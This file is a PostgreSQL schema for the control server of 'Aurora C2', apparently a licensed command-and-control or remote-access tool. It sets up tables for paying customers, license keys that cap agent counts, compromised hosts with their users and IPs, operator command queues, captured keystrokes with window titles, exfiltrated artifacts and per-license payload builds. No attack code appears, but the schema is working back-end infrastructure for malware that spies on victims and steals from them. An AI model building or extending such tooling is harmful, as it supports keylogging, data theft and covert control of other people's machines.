-- Aurora C2 control-plane schema (PostgreSQL 13+).

CREATE TABLE IF NOT EXISTS customers (
    id         TEXT PRIMARY KEY,
    name       TEXT NOT NULL,
    notes      TEXT NOT NULL DEFAULT '',
    created_at TIMESTAMPTZ NOT NULL DEFAULT now()
);

CREATE TABLE IF NOT EXISTS users (
    id            TEXT PRIMARY KEY,
    customer_id   TEXT REFERENCES customers(id) ON DELETE SET NULL,
    email         TEXT NOT NULL UNIQUE,
    password_hash TEXT NOT NULL,
    role          TEXT NOT NULL CHECK (role IN ('admin', 'operator', 'viewer')),
    disabled      BOOLEAN NOT NULL DEFAULT false,
    created_at    TIMESTAMPTZ NOT NULL DEFAULT now(),
    last_login_at TIMESTAMPTZ
);

CREATE TABLE IF NOT EXISTS licenses (
    id          TEXT PRIMARY KEY,
    customer_id TEXT REFERENCES customers(id) ON DELETE SET NULL,
    key         TEXT NOT NULL UNIQUE,
    name        TEXT NOT NULL,
    status      TEXT NOT NULL DEFAULT 'active' CHECK (status IN ('active', 'revoked')),
    max_agents  INTEGER NOT NULL DEFAULT 10,
    expires_at  TIMESTAMPTZ,
    notes       TEXT NOT NULL DEFAULT '',
    created_by  TEXT,
    created_at  TIMESTAMPTZ NOT NULL DEFAULT now(),
    revoked_at  TIMESTAMPTZ
);

CREATE TABLE IF NOT EXISTS agents (
    id           TEXT PRIMARY KEY,
    license_id   TEXT NOT NULL REFERENCES licenses(id) ON DELETE RESTRICT,
    customer_id  TEXT REFERENCES customers(id) ON DELETE SET NULL,
    name         TEXT NOT NULL DEFAULT '',
    hostname     TEXT NOT NULL DEFAULT '',
    username     TEXT NOT NULL DEFAULT '',
    os           TEXT NOT NULL DEFAULT '',
    arch         TEXT NOT NULL DEFAULT '',
    version      TEXT NOT NULL DEFAULT '',
    pid          INTEGER NOT NULL DEFAULT 0,
    ip           TEXT NOT NULL DEFAULT '',
    capabilities JSONB NOT NULL DEFAULT '[]',
    info         JSONB NOT NULL DEFAULT '{}',
    online       BOOLEAN NOT NULL DEFAULT false,
    first_seen   TIMESTAMPTZ NOT NULL DEFAULT now(),
    last_seen    TIMESTAMPTZ NOT NULL DEFAULT now()
);

CREATE TABLE IF NOT EXISTS commands (
    id             TEXT PRIMARY KEY,
    agent_id       TEXT NOT NULL REFERENCES agents(id) ON DELETE CASCADE,
    operator_id    TEXT,
    operator_email TEXT NOT NULL DEFAULT '',
    type           TEXT NOT NULL,
    args           JSONB NOT NULL DEFAULT '{}',
    status         TEXT NOT NULL DEFAULT 'queued'
                   CHECK (status IN ('queued', 'sent', 'done', 'error', 'cancelled', 'timeout')),
    output         TEXT NOT NULL DEFAULT '',
    error          TEXT NOT NULL DEFAULT '',
    result         JSONB,
    created_at     TIMESTAMPTZ NOT NULL DEFAULT now(),
    sent_at        TIMESTAMPTZ,
    completed_at   TIMESTAMPTZ
);

CREATE TABLE IF NOT EXISTS events (
    id         BIGSERIAL PRIMARY KEY,
    agent_id   TEXT NOT NULL REFERENCES agents(id) ON DELETE CASCADE,
    kind       TEXT NOT NULL,
    data       JSONB NOT NULL DEFAULT '{}',
    created_at TIMESTAMPTZ NOT NULL DEFAULT now()
);

CREATE TABLE IF NOT EXISTS keylogs (
    id       BIGSERIAL PRIMARY KEY,
    agent_id TEXT NOT NULL REFERENCES agents(id) ON DELETE CASCADE,
    vk           INTEGER NOT NULL DEFAULT 0,
    key          TEXT NOT NULL DEFAULT '',
    text         TEXT NOT NULL DEFAULT '',
    window_title TEXT NOT NULL DEFAULT '',
    ts           TIMESTAMPTZ NOT NULL DEFAULT now()
);

CREATE TABLE IF NOT EXISTS artifacts (
    id         TEXT PRIMARY KEY,
    agent_id   TEXT NOT NULL REFERENCES agents(id) ON DELETE CASCADE,
    command_id TEXT,
    kind       TEXT NOT NULL,
    name       TEXT NOT NULL,
    path       TEXT NOT NULL,
    size       BIGINT NOT NULL DEFAULT 0,
    sha256     TEXT NOT NULL DEFAULT '',
    mime       TEXT NOT NULL DEFAULT '',
    meta       JSONB NOT NULL DEFAULT '{}',
    created_at TIMESTAMPTZ NOT NULL DEFAULT now()
);

CREATE TABLE IF NOT EXISTS builds (
    id          TEXT PRIMARY KEY,
    name        TEXT NOT NULL,
    license_id  TEXT NOT NULL REFERENCES licenses(id) ON DELETE CASCADE,
    customer_id TEXT,
    server_url  TEXT NOT NULL,
    options     JSONB NOT NULL DEFAULT '{}',
    path        TEXT NOT NULL,
    size        BIGINT NOT NULL DEFAULT 0,
    sha256      TEXT NOT NULL DEFAULT '',
    created_by  TEXT,
    created_at  TIMESTAMPTZ NOT NULL DEFAULT now()
);

CREATE TABLE IF NOT EXISTS audit_logs (
    id          BIGSERIAL PRIMARY KEY,
    actor_id    TEXT,
    actor_email TEXT NOT NULL DEFAULT '',
    action      TEXT NOT NULL,
    target      TEXT NOT NULL DEFAULT '',
    details     JSONB NOT NULL DEFAULT '{}',
    ip          TEXT NOT NULL DEFAULT '',
    created_at  TIMESTAMPTZ NOT NULL DEFAULT now()
);

CREATE INDEX IF NOT EXISTS idx_agents_customer ON agents (customer_id);
CREATE INDEX IF NOT EXISTS idx_agents_license ON agents (license_id);
CREATE INDEX IF NOT EXISTS idx_agents_online ON agents (online);
CREATE INDEX IF NOT EXISTS idx_commands_agent ON commands (agent_id, created_at DESC);
CREATE INDEX IF NOT EXISTS idx_commands_status ON commands (status);
CREATE INDEX IF NOT EXISTS idx_events_agent ON events (agent_id, created_at DESC);
CREATE INDEX IF NOT EXISTS idx_keylogs_agent ON keylogs (agent_id, id DESC);
CREATE INDEX IF NOT EXISTS idx_artifacts_agent ON artifacts (agent_id, created_at DESC);
CREATE INDEX IF NOT EXISTS idx_audit_created ON audit_logs (created_at DESC);
